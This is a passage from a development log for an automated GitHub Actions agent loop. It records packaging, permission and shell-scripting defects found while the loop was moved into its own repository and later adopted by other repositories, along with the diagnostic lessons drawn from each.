plausible one and acted on the sound ones, which is the discrimination the channel was built for.
Per §10 the thread stayed open, and both arguments went into `parity.md` §10 rather than living only
in a review thread.

### A silent failure that was not the one it looked like

Fifteen issues were published for the loop's own backlog, two of them carrying `agent:implement` in
the create call. Nothing ran.

**The real cause, and it is permanent.** `agent-implement.yml` triggers on `issues: types:
[labeled]` and gates on `github.event.label.name`. Labels supplied in the *create* call produce only
`issues.opened` — they ride along in that payload, but no `labeled` event is emitted and
`github.event.label` does not exist on `opened`. So the label is genuinely on the issue, and the
workflow correctly never saw an event. This is a **fifth member of the §1 family** in
`ADOPTING.md`, alongside the four `GITHUB_TOKEN` traps, and it has the same signature: the label
appears, everything looks right, nothing happens. Anything publishing issues programmatically must
label in a **separate call** from creation.

**The cause that was not real.** Removing and re-adding the label through the same tool did not
dispatch either, which looked like a second, independent trap — an app identity's label adds being
suppressed the way `GITHUB_TOKEN`'s are. That got stated as a finding, with the corollary that
`parity.md` §9.4's GitHub App plan would break the cascade rather than fix it.

Wrong. GitHub Actions was having a platform incident during that window. Retested at 19:39 the same
day by labelling jeffwlawson/winget-manifest-lint#90 from the identical identity: run 41 dispatched normally, and the agent worked
the issue. §9.4 is unaffected.

**The lesson is about diagnosis, not about labels.** A platform incident and the documented
anti-recursion rule produce an *identical* signature from inside the repo — label present, no run,
no error, nothing in any log. One observation cannot separate them, and the wrong conclusion is the
more expensive one, because it invents a structural constraint that then shapes design decisions
(here, nearly writing off the GitHub App path). The discipline that keeps working elsewhere in this
log applies: the anti-recursion rule is documented and *retestable*; an outage is neither, so
re-running the experiment later is the cheap check that separates them. It cost one relabel.

### A human error the loop caught

The `implement.ts` line number in jeffwlawson/winget-manifest-lint#101 was written as `:58` from memory. It is `:56`. jeffwlawson/winget-manifest-lint#104's fix
agent re-derived it and got it right. Same lesson as the `git check-ref-format` entry above, failed
rather than passed this time: one `grep` would have settled it, and the cost of not running it was
a wrong line number published in an issue body that an agent then implemented from.

---

## 2026-08-08 — The first PRD chain, and the trap it set for itself

PRD jeffwlawson/winget-manifest-lint#88 ran its slices into a single branch as designed. Slice 5 (jeffwlawson/winget-manifest-lint#112) died immediately at
`required("BASE_REF")`, and the PR comment read `(no reason file written)`.

The cause is the seam this loop has now been bitten by twice, arriving from the opposite
direction. `agent-implement-prd` takes its **workflow YAML from `main`** and its **runner code from
the PR branch**. Slice 3 had just added `BASE_REF` to the reusable workflow and made
`implement-prd.ts` require it. So the branch's runner demanded an input that `main`'s workflow had
never heard of, and every subsequent slice was dead on arrival.

### The inversion matters more than the instance

The stale-runner trap already in this log is *old scripts on the branch, new YAML on `main`*. This
is *new scripts on the branch, old YAML on `main`* — the same split brain, reached by going
forwards instead of backwards, and the existing framing does not cover it. There is no staleness
here at all. Both halves are current; they are current *as of different commits*.

That generalises to a rule the PRD tier makes unavoidable: **a PRD that refactors the runner
executing it has a split brain by construction.** Not by accident, not by neglecting to rebase —
by construction, because the contract between YAML and runner is being edited by the thing the
contract is running. Every slice after the one that changes the interface is doomed, and the fix
lives in a PR that cannot merge until those slices finish. A genuine deadlock, broken only by
hand.

Pinning the runner to a published version **in the workflow YAML** closes it, because then both
halves move together and a branch cannot advance one without the other. That is what jeffwlawson/winget-manifest-lint#113 does,
and it is worth recording that the argument for the versioned package arrived here from a second,
independent direction — it was adopted for extraction and turns out to be the only thing that
makes the PRD tier safe on its own plumbing.

### One signature, two causes

`required()` exits 1 **without** writing `failure_reason.txt`, so the comment says
`(no reason file written)`. That is the identical signature to the `agent-fix` rename stranding
old branches, already in Pending below. Two unrelated causes, one indistinguishable symptom, and
the symptom is precisely the absence of information. The cheap fix is for `required()` to write
the reason file before exiting; until it does, that string means "look at the run log", not
"module resolution failed".

---

## 2026-08-09 — Moving the loop out, and reversing a recommendation to get there

The reframe at the top of this log — the linter is the testbed, the agent loop is the deliverable
— became an actual repository decision (jeffwlawson/winget-manifest-lint#114). Two findings settled it, and the first is the one
that matters.

**The remote path has never executed.** All five callers jeffwlawson/winget-manifest-lint#113 produces read
`uses: ./.github/workflows/agent-review-reusable.yml`. A local path. Every adopting repo will use
`uses: jeffwlawson/agent-workflows/...@v1`, and a host repo can never exercise that, because it is
not an adopter. So the extraction is complete and *entirely untested in the configuration anyone
else will run*. Moving the loop out converts this repo from host into first adopter, which is not
a downgrade of the testbed — it is the first time the testbed tests the real thing.

**The seam is clean enough to move cheaply.** Across the 20 runner files, `winget` appears once,
in a comment in `review/review.ts` explaining what the corpus check contributes. The cost of
moving only rises with each consumer, and there is currently one.

### The reversal

The recommendation given was: merge jeffwlawson/winget-manifest-lint#113, publish `0.1.0` from *here*, then migrate — on the
grounds that publishing validates the workflow before also changing its address. The pushback was
one line: does that have to happen here?

It did not, and the argument did not survive being checked. `.sandcastle/agent-workflows` is
**not an npm workspace** — the root lockfile has no entry for it. The publish workflow runs
`npm ci` at the root and `npm publish` in the subdirectory, so the build resolves `tsc` by walking
up into the root's `node_modules`. In the new repo the package is the root and installs its own
dependencies. Publishing here would have exercised a resolution path that ceases to exist on
migration: a green run producing **evidence for the wrong configuration**.

The general form is worth stating because it will recur. *Validate before you move* is a sound
instinct, and it inverts exactly when the move is what changes the thing being validated. Any
pre-migration smoke test has to be checked against that, and the check is mechanical: name what
the test exercises, then ask which of those survive the move.

The deadlock reasoning was real but was pointed the wrong way. jeffwlawson/winget-manifest-lint#113 and the publish are a package
deal — its callers `npx` a version that does not exist, so merging without publishing takes the
whole loop down. Which means "can the publish wait?" was only ever "can jeffwlawson/winget-manifest-lint#113 stay unmerged?", and
it can, indefinitely, because `main` still runs the runner from the checkout with `npx tsx`.

### A dependency that resolves by coincidence

Found while arguing about the above, not by any check. `.sandcastle/agent-workflows/package.json`
declares `typescript: 5.9.3` in `devDependencies`. It is never installed. The build works because
the root pins the same 5.9.3 and Node walks up to find it.

Green today, wrong the day either version moves, and the failure would be a compile against a
compiler nobody chose. **A declared dependency that is never installed is worse than an
undeclared one**, because it reads as satisfied — `npm ci`, `npm run verify` and the publish
workflow all pass without noticing. The migration fixes it as a side effect of the package moving
to a repo root, which is the wrong reason for it to be fixed and no reason to leave it unrecorded.

### Work parked on an unmerged branch nearly left with the repo

197 lines — `ADOPTING.md` §1's fifth silent failure, the §3 amend-before-labelling note, and 161
lines of this log — sat on a pushed branch with **no pull request**. The migration plan's
`git filter-repo` reads jeffwlawson/winget-manifest-lint#113's branch, which contains none of it. It would have succeeded and
dropped all of it, silently, because that is what a successful filter does.

An unmerged branch is invisible to every tool that reasons about "the repo", and to every person
who assumes the default branch is the state of the work. What surfaced it was a three-way line
count across `main`, this branch and jeffwlawson/winget-manifest-lint#113's branch — run only because the migration forced the
question *which ref does history come from?* Nothing in the ordinary loop asks that. Before any
history-rewriting move, enumerate the refs that hold work, not the files.

---

## 2026-08-09 (later) — A green publish that shipped a broken package

`v0.1.0` published from the new repository in fourteen seconds, every step green, and the package
it put on the registry could not be run.

`npm publish` normalises the manifest before upload and **drops a `bin` entry whose path starts
with `./`**. It says so — `"bin[agent-workflows]" script name dist/cli.js was invalid and removed`
— in the middle of four other warnings, and then publishes successfully. Exit code 0. Green check.

Every one of the five reusable workflows invokes `npx --yes @jeffwlawson/agent-workflows@<v> <cmd>`.
Against `0.1.0` that resolves the package and finds no command. The entire loop would have failed
at the same step in every consuming repo.

### Why nothing caught it

Four separate checks pass on a broken package, and each fails for a different reason:

- **The tarball is correct.** `dist/cli.js` is present, and the `package.json` *inside* the tarball
  still names it. Only the registry manifest loses the entry. Inspecting the artefact cannot find
  this.
- **`npm pack` does not reproduce it.** Packing keeps the entry; only `publish` normalises.
- **npm 10 does not reproduce it.** The local check ran on Node 22 / npm 10.9.7, which accepts
  `./`. CI runs `.nvmrc`'s Node 24 with npm 11, which does not.
- **The local `npm pack --dry-run` had a stale `dist/`** from an earlier build, so even the shape
  of the problem was hidden.

The only signal that exists is a string in the publish output. So the guard is a CI step that runs
`npm publish --dry-run` under the `.nvmrc` Node and greps for `invalid and removed` — verified to
fail on the broken manifest and pass on the fixed one, because a guard nobody has seen fail is a
guard nobody knows works.

### The diagnosis was nearly wrong, and the cheap test settled it

The log looked conclusive. `No bin file found at dist/cli.js` appears at 15:11:18.878 and `prepack`
starts at 15:11:18.903 — so npm validated `bin` **before** the build created `dist/`, and the
obvious conclusion was an ordering problem: the file genuinely did not exist yet.

That conclusion was wrong, and it would have produced a wrong fix — committing a stub `dist/cli.js`,
or restructuring the build to run before packing. A four-cell matrix over `{./dist/cli.js,
dist/cli.js} × {dist present, dist absent}` took one command and showed the entry is removed
whenever the path starts with `./`, **including when the file is present**. The "No bin file found"
line was a red herring produced by the same absent directory, sitting next to the real error and
pointing away from it.

Same lesson as the `git check-ref-format` entry, and the opposite outcome to the `implement.ts:58`
one: the difference between a right and a wrong fix here was a single command, run before writing
anything.

### What it says about the loop

`0.1.0` cannot be reclaimed — GitHub Packages will not accept a republish of a published version —
so the fix ships as `0.1.1` and the burned version stays on the registry as a permanent artefact of
this. That is the cost of a green run that was not checked: not the bug, which was one character,
but the version number that can never be used again.

---

## 2026-08-09 (later still) — The last unknown, answered in eight seconds

The migration had exactly one open question that no amount of reading could settle: GitHub Packages
refuses anonymous installs even for public packages, so a token is always required — but does a
*consuming* repository's own `GITHUB_TOKEN`, holding nothing but `packages: read`, suffice for a
package owned by a *different* repository? Or does that need a package-level grant, or a PAT?

The answer decides a line in `ADOPTING.md` that every adopter follows, and getting it wrong costs
them a 401 that reads like a bad credential rather than a missing grant. **It suffices.** A probe
in `winget-manifest-lint` — one job, `packages: read`, `NODE_AUTH_TOKEN` from `GITHUB_TOKEN`, a
single `npx --yes @jeffwlawson/agent-workflows@0.1.1 --help` — printed the CLI usage and exited 0.
Eight seconds of runner time.

### Two things it settled that it was not designed to settle

`--help` was chosen over a real subcommand because it needs no inputs. It also happens to exercise
**`bin` resolution**, which is exactly what `0.1.0` shipped broken: a package whose `bin` was
stripped resolves fine and then has no command to run. A clean usage banner is proof of the
registry read *and* the packaging fix, from one command.

And the probe did not need the scratch repository the plan called for. `winget-manifest-lint` is
already a different repository, already holds the secrets, and is the actual first adopter — so
probing there tested the real configuration rather than a proxy for it. The plan's reason for a
scratch repo was that a failure must not take down the loop, and that reason applies to *rewriting
the five callers*, not to a read-only workflow on a branch that touches nothing. Reaching for the
isolated environment out of habit would have tested something less true, more slowly.

### The shape worth keeping

A push-triggered workflow on a branch, run once, then reverted. `workflow_dispatch` could not do it
— dispatch only registers on the default branch, so answering the question would have meant merging
the probe first. The whole exchange left no trace beyond this entry and two force-pushes on a branch
that was already disposable.

---

## 2026-08-09 (last) — The loop runs on itself from another repository, and two absences read as failures

`winget-manifest-lint` stopped hosting the loop and started consuming it (jeffwlawson/winget-manifest-lint#116): five caller
workflows pinned to `@v0.1.1`, the runner tree deleted, `+187/-8,298`. Then the whole chain ran
unattended through the cross-repo path on the first attempt — issue labelled, implement resolved
`jeffwlawson/agent-workflows/.github/workflows/implement.yml@v0.1.1`, `npx`'d the published
package, opened a PR, CI passed, review cascaded and returned *"Merge. Clean, correctly scoped
documentation fix with no findings."*

That path could never be rehearsed. `pull_request_target` takes its YAML from the base branch, so
a caller stub on a feature branch never fires: these files did nothing at all until they were on
`main`. The only test available was the real one.

The review verified the pin itself — *"a tag, not a branch"* — which is the property with no
runtime symptom when wrong, and the one a test was written for the same afternoon. Two independent
checks of the same invariant, neither aware of the other, is roughly the shape this loop is for.

### An empty label set is not an unapplied label

Between labelling the issue and checking on it, this session's worker restarted. The label read back
as **absent**, which looked like a lost write, so it was applied again. It had not been lost: the
implement workflow's *Transition labels* step **removes `agent:implement`** as part of running. The
first run had already opened the PR while the check was happening.

The second run refused correctly — *"Refused to run: …/pull/118 already targets this issue"* — which
is exactly what that preflight exists for, and the cost was one wasted run and a confusing comment
on a fresh issue. But the guard caught an error that should not have been made. **`agent:implement`
absent means one of two things**: never applied, or applied and consumed. The distinguishing
evidence is not the label — it is whether a run exists, or whether a PR already closes the issue.
Check the runs, not the labels.

### A rejected lease is not always a concurrent push

An hour later, `git push --force-with-lease` rejected with `stale info` — twice, including once with
the lease pinned explicitly. That message means "the remote moved under you", so the natural reading
is that something else pushed.

Nothing had. **GitHub had auto-deleted the branch when its pull request merged**, and
`origin/<branch>` was a stale local tracking ref still naming the old commit. The lease was
asserting against a ref that no longer existed. `git fetch --prune` made it visible immediately, and
the push then needed no force at all — it was an ordinary branch creation.

Reaching for plain `--force` at the first rejection would have worked, silently, and taught nothing.
It would also have been the wrong habit: the two-failure sequence is what surfaced that the branch
was gone.

### The shape both share

Two hours apart, the same error: **an absence read as a failure**. A missing label meant the
workflow had consumed it. A missing remote branch meant the merge had cleaned up. In both cases the
system had done something *correct* and left a gap where the evidence used to be, and in both cases
the wrong inference was the one that assumed the gap meant nothing had happened.

The cheap discipline is the one this log keeps arriving at from new directions: when a check comes
back empty, establish whether the thing was never done or already done, before acting on the
emptiness. One `gh run list`, one `git fetch --prune`.

---

## 2026-08-09 (self-hosting) — Twenty minutes to find what the testbed could not

The loop was wired to run in its own repository — five callers pinned to the last release — and
inside twenty minutes it hit a bug that `winget-manifest-lint` is structurally incapable of
producing. That is the whole argument for the migration, and it is now evidence rather than
reasoning.

`npx --yes @jeffwlawson/agent-workflows@0.1.1 implement` → `sh: 1: agent-workflows: not found`,
exit 127, before any runner code ran. The published package was fine; the same command works in
winget. **Here the checkout *is* the package.** `cwd` held a `package.json` with that name at that
version, which satisfies the spec, so npx used what was already present — and that copy has no
`dist/`, because CI installs without building. A name collision between a repository and its own
artifact.

The lesson is not the flag that fixed it. It is that **a testbed in another repository cannot
exercise the one configuration where the tool and its subject are the same thing**, and that is
precisely the configuration this project now ships to itself.

### Diagnosis worked because the reproduction was cheap

The candidates could not be tested against the real package without GitHub Packages auth. Making a
throwaway directory whose `package.json` claimed the name and version of a *public* package
reproduced the failure exactly, in seconds, and made the matrix runnable:

| | npm 10.9.7 | npm 11.16.0 |
|---|---|---|
| `npx --yes --ignore-existing pkg@ver` | reuses local | reuses local |
| `npx --yes --package=pkg@ver -- cmd` | reuses local | — |
| `npm exec --prefix "$RUNNER_TEMP" …` | **fetches** | **fetches** |

`--ignore-existing` is the answer the documentation suggests and it is a no-op on both. Two further
properties were checked rather than argued, because both would have failed silently: `--prefix`
moves the *install* and not the process `cwd`, so the runner still does its git work in the
checkout; and where no colliding package exists — every consuming repo — the new form behaves
identically to the old. That second check mattered more than it looked: the invocation lives in the
**reusable** workflow, so it could not be scoped to this repository even in principle. Fixing one
repo's problem shipped a change to every consumer.

## The failures here are packaging, never logic

Two versions were burned in one day and neither was a code defect.

- **0.1.0** published with its `bin` entry silently stripped, because the path began with `./`.
  `npm publish` drops it, reports it among four other warnings, and exits 0.
- **0.1.2** published the entire test suite — 32 files and 68.8 kB against 24 and 31.0 kB, including
  an 89 kB workflow test — because the tests moved into the repository while `tsconfig.json` still
  said `include: ["**/*.ts"]`.

Three times now the build has swallowed a sibling directory that did not exist when it was written:
`.sandcastle/` when the package moved to a repo root, `docs/` when `copy-assets` began walking from
that root, and `tests/` when they arrived. **Every one is the same mistake — defining the output as
"everything except", then adding an exception each time something new appears.**

The runner code has not been the weak part once. That should decide where the next guard goes: the
suite is 432 tests over behaviour and had, until today, nothing that looked at what actually ships.

## A guard nobody has watched fail is not a guard

The tarball check written for the second of those defects reported **"clean" on the broken build**.
A shell-escaping slip in the harness produced an invalid regex, node exited non-zero, the captured
output was empty — and empty is exactly what "nothing leaked" looks like.

It would have been committed as verified. What caught it was extracting the step from the YAML and
running it against a deliberately broken build, where it must exit 1 and name the files. The real
regex had been correct all along; the *harness* was lying, which is worse, because the harness is
what produces the confidence.

This is the third form of the pattern in one day, after a label read as absent when the workflow had
consumed it and a rejected `--force-with-lease` read as a concurrent push when the branch had been
deleted. The earlier entry framed it as *never done versus already done*. Add a third: **or never
actually ran.** When a check comes back empty, the question is not only what the emptiness means —
it is whether the check executed at all.

## Two smaller things

**The loop was wired and completely inert**, because none of the `agent:*` labels existed in the new
repository. Everything else was in place: callers, secrets, pinned refs. A label must exist before it
can be applied — `ADOPTING.md` §1's own trap, sprung on the person who wrote it. The strongest
argument yet for `doctor` (#6), which would have said so in one command.

**The six moved issues were recreated, not transferred.** GitHub's transfer copies a body verbatim,
and every one needed rewording: stale line numbers (`common.ts:206` had become `:229`), blockers
that had since closed, and in two cases work the migration had already done. Transfer preserves
history at the cost of accuracy; for issues nobody had commented on, accuracy won.

## Recorded elsewhere, deliberately not repeated here

- Why the callers pin a remote tag rather than a local path, and what that costs — `CLAUDE.md`.
- The three layers, the trust boundary, and the invariants with no runtime symptom — `CONTEXT.md`.
- The `npx` collision and its fix — the comment above the invocation in each reusable workflow, and
  issue #8.
- What the tarball may contain, and why the `bin` check could not catch it — `ci.yml`.
- The release order, and which pins move together — `CLAUDE.md` §Releasing.

---

## Pending — not yet exercised

The full cycle is proven, including replies, resolution, and conflict resolution. Still
unexercised or outstanding:

- **Stale agent scripts — the tooling half is now fixed, the conventions half is not** (jeffwlawson/winget-manifest-lint#96). The
  worked-out design was a check in the **YAML**, which is always current even when the scripts it
  guards are stale, comparing the PR head against `main` for two different things: `.sandcastle/**`
  differing means the tooling is wrong and the run should **refuse**; `CONTEXT.md`/`CLAUDE.md`
  differing means the agent is applying superseded *conventions*, which should be **reported into
  the prompt** rather than refused.

  Packaging the runners took the first half out of the design's hands entirely. There is no longer
  a checked-out script to be stale: the workflow names a version, the workflow is base-controlled,
  so the runner is. Detection was never needed for that half — the property is structural.

  What survives is the second half, unchanged and still unbuilt: an old branch carries old
  conventions, which is a weaker failure than running old code, and `agent:update-branch` by hand
  is still the answer. Deliberately not "is the branch behind `main`" — that is true of nearly
  every PR nearly always, and a check that always fires is one nobody reads. Ordinary `src/`
  divergence is what GitHub's own "require branches up to date" setting is for.

  One note on the deferral, since the original entry argued for it: had the detector been built
  when it was designed, it would have been a check watching a divergence this slice deletes. Not
  building it was cheaper than building it and then removing it.
- **`agent:fix`'s refusal path has never run.** Every fix run so far had feedback to act on. The
  "no trusted feedback" refusal is implemented but untested.
- **Shared-setup extraction still pending.** Four workflows now duplicate
  checkout → node → npm ci → install-Claude-Code. A composite action is the obvious cleanup.
- **`AGENT_PAT` expiry is now tracked, and the token expires 2026-08-21.** `token-expiry.yml` checks
  it weekly and files a reusable issue plus a red run once it is inside 21 days. Its very first run
  fired: 20 days remaining, which means this had roughly three weeks left when nobody was looking.
  Rotating the token is still a manual act, and the check only removes the *silence*, not the
  dependency — a GitHub App with per-run tokens (`parity.md` §9.4) retires the problem instead of
  monitoring it.
- The corpus is a **2.6% stride sample** (4,000 of 155,150) at one pinned SHA. Clean there is
  strong but not exhaustive evidence; a rule could still have a false positive on an unsampled
  manifest. Raising `MAX_PACKAGES` or bumping the pinned SHA are the levers, at the cost of CI
  minutes.
- Corpus `checkout` of winget-pkgs is the slow step (~6 min). Not cached. If it becomes painful,
  caching by SHA is the tunable the original issue (jeffwlawson/winget-manifest-lint#22) called for.
- Actions are on `@v4` (Node 20 deprecation warning). Bump to `@v5` eventually.
- Remaining backlog is **9 open issues** (8 rules plus jeffwlawson/winget-manifest-lint#23, a parser change), mechanical now.
  Batching answered the "one-by-one or several at once" question in the 2026-07-25 entry: batching
  is cheaper than predicted, and its cost scales with how *adjacent* the new registry names are.
- **A declined review thread is open on jeffwlawson/winget-manifest-lint#64** — the review suggested swapping one trusted bot
  spelling for the other on the grounds it exercises a different code path; it does not, since both
  are members of the same `TRUSTED_BOT_LOGINS` set. Left open on purpose, per §10: the person
  declining should not also be the person closing the argument.
- **`agent-explore` and the PRD tier are recorded as superseded, not deferred** (`parity.md` §1,
  added in jeffwlawson/winget-manifest-lint#74). Both are answers to *how does a well-specified issue come to exist?* — upstream
  assesses a spec you may not have written, CVM generates one top-down — and both are covered here
  by local planning skills, as standing practice rather than a temporary state. The residual neither
  covers is **a small issue written quickly and confidently**, which is where all six spec errors
  came from and which is below the threshold at which anyone invokes a planning skill. `explore`
  only half-addresses it: its prompt verifies claims *against the code*, and three of the six were
  wrong about winget, not about this repo.
- **Variables reaching `git` still go through `/bin/sh`** (jeffwlawson/winget-manifest-lint#75). Not exploitable — the fork guard
  and write-access boundary both hold — but the repo already made the argv-over-string decision once
  for `gh`, and jeffwlawson/winget-manifest-lint#73 was the first time a variable entered a `git` command. It got a doc-comment
  instead. A comment depends on the next reader; `execFileSync` does not.
- **The `agent-fix` rename can strand branches created before 2026-08-02.** A PR whose branch still
  has `.sandcastle/agent-workflows/implement-pr/` dies on module resolution before
  `failure_reason.txt` is written, so the comment reads "(no reason file written)". Recovery is
  `agent:update-branch`, whose runner the rename did not touch. No such branches remain open today.

## 2026-09-17 — First private adopter: the CI wait was never granted `checks: read`

`mealie-mcp-server` is the first repository to adopt this loop while **private**, and it found a
grant missing since v0.1.0. `agent-review`'s CI wait polls the check-runs API; a public repository
serves that endpoint without `checks: read`, so `winget-manifest-lint` and this repo both worked
without ever declaring it. On a private repo the same call returns
`403 Resource not accessible by integration`.

The permission was the defect. What made it cost fifteen minutes instead of one was
`pending_count`'s `|| echo 0`, and it is worth recording that the shape had **two** silent
outcomes, not one:

- a clean non-zero exit became `0`, read as "nothing pending", and the review ran blind immediately;
- a 403 whose body reached stdout became `{"message":…}0`, which `-eq` rejects as non-numeric on
  every iteration — so the loop never broke, spun the full `WAIT_SECONDS: 900`, and reviewed blind
  at the end anyway.

The observed symptom was the second: `Waiting for {"message":"Resource not accessible by
integration",…}0 check(s)…` repeating every 20 seconds. It reads as a hang. It is not — it is a
permission error wearing a counter's clothes, and the deadline would have ended it.

Two things generalise from this.

**A default over a failed call is not a fallback, it is a lie with a plausible value.** `|| echo 0`
was written for a transient blip and did its job for every public repo; the first real failure it
met, it converted into an answer. The count now returns nothing on failure and the loop matches
non-numeric explicitly, says so with `::error::`, writes the absence into the evidence the agent
reads, and breaks — waiting cannot fix a 403.

**Public-only piloting hides every permission a public repo does not need.** Nothing in the test
suite could have caught this: the YAML was valid, the halves agreed with each other, and the
assertion held the pair equal rather than against a table of what the job actually calls. The
permissions test now names `checks: read` explicitly for review, which is the one place a table
beats an equality — the equality says the halves match, and both halves were wrong together.

**The first fix widened the arm it was narrowing, and review caught it.** Replacing the default
with "anything non-numeric is a failure" quietly took in a second input: `gh api --paginate --jq`
applies the filter *per page*, so a commit with more than one page of check runs (>30) prints
`0\n0` — several counts and no total. That is not a failure, but it is not a number either, so the
new arm classified it as one and would have skipped the CI wait outright while printing a
`checks: read` diagnosis at a repo whose permissions were fine. The old code got this input wrong
too — `-eq` rejected it and the loop spun — but it spun to the deadline and the listing below still
collected results, so the regression would have been *more* wrong, on a bigger repo, in a way that
again says something confident and false. `--slurp` makes the filter run once over every page, so
the pattern means what its comment says. The general shape: replacing a lie with a classification
only helps if the classification's boundaries are the real ones, and "not a number" was never the
same set as "no answer".

## 2026-09-19 — Three changes verified by reading them, and the one that never ran at all

`gh api --paginate --slurp --jq` is not a valid invocation. gh rejects the combination at
flag-parse time — *the `--slurp` option is not supported with `--jq` or `--template`* — before it
makes a request. `pending_count` in `review.yml` was written that way in #16, shipped in v0.1.5, and
had therefore never once returned a count when #28 was filed a day later. Every review in between
ran with no CI evidence, and said so in its own words: *"No checks reported"*, *"Because CI reported
no checks, I ran the packaging guard by hand"*, *"no CI check is reported on this PR at all, though
`ci.yml` triggers on PRs to `main`."* The last of those was checkable and false — `ci.yml` had
passed on that exact head commit minutes earlier. The reviewer was not wrong about what it could
see. It could see nothing.

### The chain is the interesting part, because every link was a correct fix

1. v0.1.0–v0.1.4: `checks: read` missing. Public repos serve the endpoint anyway, so nothing failed
   until the first private adopter (2026-09-17, above).
2. #16 added the grant and replaced `|| echo 0` with an explicit non-numeric arm, so a failed call
   would stop loudly instead of spinning out the 900-second budget.
3. The review on #16 found that arm too wide: `--paginate --jq` filters per page, so >30 check runs
   prints `0\n0`, which the arm would misread as a failure.
4. The fix for *that* was `--slurp` — correct about pagination, and an invocation gh refuses.

Step 4 was never executed against anything. The review verified the *pattern*, the tests asserted
the *shape of the command string*, and `npm run verify` cannot run `gh`. Nothing in the loop invokes
it. **The only thing that worked was the loud failure from step 2** — without it, `|| echo 0` would
have made `pending` a plausible `0` and the blindness would have been silent. Instead every review
announced it, for a day, which is how it was found.

### Executing the step found two things reading it had not

The fix is one filter pass over all pages, which is what #16's review asked for, written as gh
actually accepts it: `--paginate --slurp` piped into standalone `jq`. Standing the step up against a
recorded `gh` (`tests/review-ci-wait.test.ts`) turned up two more defects that no amount of reading
had — including reading by the person writing the fix, who had both of them wrong in the first
draft.

**A `run:` block with no `shell:` runs under `bash -e`.** So `pending=$(pending_count)` does not
merely record a failure, it *ends the step* — before the arm that exists to report it. That is why
the affected reviews said "no checks reported" (the runner's wording for an empty file) rather than
the "could not read this commit's check runs" sentence the arm writes into the evidence. The
diagnosis #16 added had been unreachable since the day it was added, and the issue describing this
bug assumed, reasonably, that it was firing.

**Under `--slurp`, a failed request still writes JSON to stdout.** A 403 prints its error body
inside the outer array; a connection failure prints `[]`. Through this filter `[]` is a count of
zero — "nothing pending" — which is precisely the lie with a plausible value that the 2026-09-17
entry above was written about, arriving by a route that entry could not have anticipated. The count
is now gated on gh's exit status and never on what it printed.

### The finding that outlives the bug

Three times in two days a change was verified by reading it rather than running it, and twice that
was not enough: the `checks: read` grant (caught by a private adopter, not by us) and `--slurp
--jq` (caught by its own victims). In both cases the assertions matched **text**, so they were green
against a command that could not run.

The tests here are unusually good at holding two files in agreement, and that is most of what this
suite is for. They cannot tell whether a shell command is valid, and the review step is almost
entirely shell. `tests/review-ci-wait.test.ts` closes that for the one step where the cost of being
wrong is a review that reasons from the diff alone: it writes the real `run:` block to a file, hands
it to `bash -e`, and puts a **replay** of `gh` on `PATH` — recorded behaviour, refusing outright any
invocation it holds no recording for, so a stub that improvises cannot become the second thing
nobody ran. The rule everything rests on, gh's refusal of `--slurp` beside `--jq`, is re-verified
against the installed binary rather than trusted to the replay; a second check runs the composed
commands through the real `gh` pointed at an unreachable host, where reaching the connection error
*is* the assertion that the flags parsed.

The generalisation, for the next shell block that gets a guard: a test that matches the text of a
command is a statement about intent, and worth keeping as one. It is not evidence the command runs,
and no amount of review turns it into that.

### Addendum, same day: the review of the fix found a third one

The `bash -e` hazard above was fixed where the count reads it, and the review on that PR pointed at
the *next* block down, where it was untouched: `gh run view "$rid" --log-failed | sed … | tail -60`
inside a group already redirected to the evidence file. `gh run view` exits non-zero whenever a
failed run's logs cannot be had, `pipefail` makes that the pipeline's status, and `-e` ends the step
there — mid-file, with `continue-on-error: true` keeping the job green and every later run's tail,
plus the `cat "$out"` dump, simply absent. Not a lie this time, but a truncation with nothing
marking where it stopped.

Worth recording because of *how* it was found. The first two defects were found by executing the
step; this one was found by reading it — by someone who had just read the argument for why reading
was not enough, and who therefore knew the shape to look for. The coverage did not catch it: the
suite had no scenario with a failed run in it, because the tail "was not what this suite covers".
So the generalisation above needs its other half. Executing a thing tells you about the paths you
executed, and a harness that can only reach three of a step's four collectors is a statement about
intent too. `GH_REPLAY_RUNS` and one recording of `run view --log-failed` closed it; what suggested
looking was a human-shaped question — *where else does this exact sentence apply?* — asked against
a fix that had just been written.

### Second addendum, same day: the third `2>/dev/null`, three lines below the fix

The review of that fix asked the same question once more, of the call the fix had walked past. The
count stopped discarding gh's stderr because *discarding it is how the invocation gh refuses stayed
invisible for a release* — and the check **listing**, three lines down, still ended `2>/dev/null`.
It is a separate call that can fail on its own (a transient 5xx, a secondary rate limit, a change to
that filter alone) on a run where the count answered and the count's arm therefore never fires. The
agent got `- (could not read check runs)` and the log said nothing at all about why. Same discard,
same consequence, one call over; the fix is the same `if`-shaped arm, with its own `::warning::`
that says the count succeeded so this is probably *not* the grant.

The scenario could not be written before it could be run. Both calls compose byte-identical argv,
so `GH_REPLAY_FAILURE` failed them together and "the count answered and the listing did not" was
not expressible — the replay now counts check-runs calls across processes and takes an ordinal to
start failing at. Worth noting as its own kind of gap: a harness can be unable to *state* a defect
as well as unable to catch one, and the second is much harder to notice, because every test in it
passes.

### Third addendum, same day: the harness inherited the budget it was built to assert on

The review of *that* fix found the hazard one level up, in the test file rather than the workflow.
The two `reports itself blind` scenarios deliberately do not override `WAIT_SECONDS`, so they run at
the step's real 900 — that is the whole force of `expect(stdout).not.toContain("Waiting for")`, which
means "the arm stopped" only because there was a fifteen-minute budget available to spin. So the
regression those two exist to catch — a `break` lost out of the error arm — did not fail them. It
*hung* them, for 900 seconds each, and vitest's own five-second timeout cannot interrupt a
synchronous `spawnSync`: it notices afterwards. A red build that takes half an hour to go red is not
meaningfully different from a stuck one.

Fixed by bounding the spawn itself (`timeout: 60_000`), and measured rather than argued: with the
`break` deleted, both cases now fail in about sixty seconds each on `expected null to be +0` — the
`null` status of a child killed by SIGTERM — instead of running to the budget.

The generalisation is the other half of this entry's own argument. Executing a step is what makes a
test able to catch a shell defect; it also hands the test every timeout, retry and sleep the step
owns. A harness that runs real code needs its own bound on that code, or the sharper coverage buys
itself a new failure mode — one that reads as infrastructure flakiness rather than as the defect it
actually is.

## 2026-09-23 — v0.3.0 posted no verdict at all, and said the adopter was to blame

The first pull request reviewed on v0.3.0 (#121) got a correct review body opening
`### 🟡 Changes recommended`, and no `agent-review` status. The step had run, and been green:

```
{"message":"Validation Failed","errors":"Validation failed: Description doesn't accept 4-byte Unicode", ... "status":"422"}
::warning::Could not post the `agent-review` verdict for a82743f. … This needs `statuses: write` in the caller …
```

The rename to Copilot code review's headings (#105) put each heading's marker — 🟢, 🟡, 🔵 — at the
front of the status description too. A review body accepts them; a commit status description
refuses any character outside the Basic Multilingual Plane, and every one of those is outside it.
